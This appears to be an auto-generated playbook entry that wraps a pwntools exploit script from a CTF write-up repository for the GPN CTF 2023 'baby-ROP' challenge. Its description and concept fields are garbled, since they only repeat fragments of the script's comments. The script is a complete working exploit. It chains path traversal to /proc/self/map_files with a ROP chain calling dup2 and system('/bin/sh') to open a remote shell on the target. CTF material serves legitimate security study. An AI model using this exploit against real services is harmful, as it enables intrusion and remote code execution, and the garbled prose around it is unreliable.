# working.exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-74AB1732F4069FAA`
> Repository: nobodyisnobody/write-ups
> Original path: GPN.CTF.2023/baby-ROP/working.exploit.py
> Source: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GPN.CTF.2023/baby-ROP/working.exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** GPN.CTF.2023
**Difficulty:** 

## Description

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

## Concept

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

## Objective

Use the documented working.exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- working.exploit
- miscellaneous
- Python
- Docker

## Tools

python, pwntools, docker

## Phases

### analysis: Review the documented script

!/usr/bin/env python -*- coding: utf-8 -*- shortcuts # return data between d1 and d2

**Expected:** The script's inputs and assumptions match the target.

### exploitation: working.exploit

Run the documented working.exploit script with challenge-specific values.

```python
#!/usr/bin/env python
# -*- coding: utf-8 -*-
from pwn import *

context.update(arch="amd64", os="linux")
context.log_level = 'info'

exe = ELF("main")
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')

# shortcuts
def logbase(): log.info("libc base = %#x" % libc.address)
def logleak(name, val):  log.info(name+" = %#x" % val)
def sa(delim,data): return p.sendafter(delim,data)
def sla(delim,line): return p.sendlineafter(delim,line)
def sl(line): return p.sendline(line)
def rcu(d1, d2=0):
  p.recvuntil(d1, drop=True)
  # return data between d1 and d2
  if (d2):
    return p.recvuntil(d2,drop=True)

if args.REMOTE:
  host, port = "baby-ROP-but-unexploitable-0.chals.kitctf.de", "1337"
elif args.DOCKER:
  host, port = "127.0.0.1", "1336"

if args.REMOTE:
  q = remote(host,port, ssl=True)
elif args.DOCKER:
  q = remote(host,port)
else:
  p = process([exe.path])
  sleep(1)
  q = remote("127.0.0.1", 1337)

# first leak program mapping via /proc/self/map_files
payload = "GET /../../../../../../../proc/self/map_files/ HTTP/1.1\r\n\r\n"
q.send(payload)
# get program base
q.recvuntil(' ..\n    \n', drop=True)
q.close()

# connect again
if args.REMOTE:
  q = remote(host,port, ssl=True)
elif args.DOCKER:
  q = remote(host,port)
else:
  q = remote('127.0.0.1', 1337)

payload = b"POST /../../../../../../../proc/self/map_files HTTP/1.1\r\n\r\n\r\n"
rop = ROP(libc)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
ret = rop.find_gadget(['ret'])[0]
fd = 4
payload += p64(pop_rdi)+p64(fd)+p64(pop_rsi)+p64(0)+p64(libc.sym[b'dup2'])
payload += p64(pop_rdi)+p64(fd)+p64(pop_rsi)+p64(1)+p64(libc.sym[b'dup2'])
payload += p64(pop_rdi)+p64(next(libc.search(b'/bin/sh')))+p64(ret)+p64(libc.sym[b'system'])
q.send(payload)
q.recvuntil('\n', drop=True)

# enjoy shell
q.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `nobodyisnobody/write-ups`
- Path: `GPN.CTF.2023/baby-ROP/working.exploit.py`
- Commit: `b9cec85168dd73a9e9329b44420024c64f48b8c1`
- URL: https://github.com/nobodyisnobody/write-ups/blob/b9cec85168dd73a9e9329b44420024c64f48b8c1/GPN.CTF.2023/baby-ROP/working.exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
